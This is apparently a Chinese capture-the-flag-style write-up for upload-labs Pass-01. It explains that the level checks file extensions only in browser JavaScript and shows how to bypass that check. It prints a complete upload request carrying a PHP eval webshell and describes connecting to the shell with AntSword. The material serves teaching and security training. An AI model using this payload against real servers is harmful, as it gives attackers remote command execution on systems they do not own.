# upload-labs Pass-01 前端校验绕过

| 项目 | 内容 |
| --- | --- |
| 位置 | Pass-01 |
| 校验 | **浏览器 JS** |
| 目标 | 上传 `.php` 并执行 |

## 一、源码要点

```html
<input type="file" name="upload_file" onchange="checkFile()">
```

```javascript
function checkFile(){
    var file = document.getElementsByName('upload_file')[0].value;
    if(file == null || file == ""){
        alert("请选择要上传的文件!"); return false;
    }
    var allow_ext = ".jpg|.png|.gif";
    var ext_name = file.substring(file.lastIndexOf("."));
    if (allow_ext.indexOf(ext_name + "|") == -1) {
        alert("该文件不允许上传，请上传" + allow_ext + "类型的文件");
        return false;
    }
}
```

**只在前端拦，服务端没有任何检查。**

## 二、绕过

| 方式 | 操作 |
| --- | --- |
| **改包** | Burp 抓包，把 `filename="shell.jpg"` 改成 `shell.php` |
| 禁用 JS | 浏览器设置里关掉 JavaScript |
| 改 DOM | F12 删掉 `onchange` |

**payload：**

```
POST /Pass-01/index.php
Content-Disposition: form-data; name="upload_file"; filename="shell.php"
Content-Type: application/x-php

<?php @eval($_POST['cmd']); ?>
```

## 三、验证

访问 `http://靶场/upload/shell.php`，用蚁剑连接或用 POST 传 `cmd=phpinfo();`。

## 四、一句话

> **前端校验 = 用户体验，不是安全边界。**
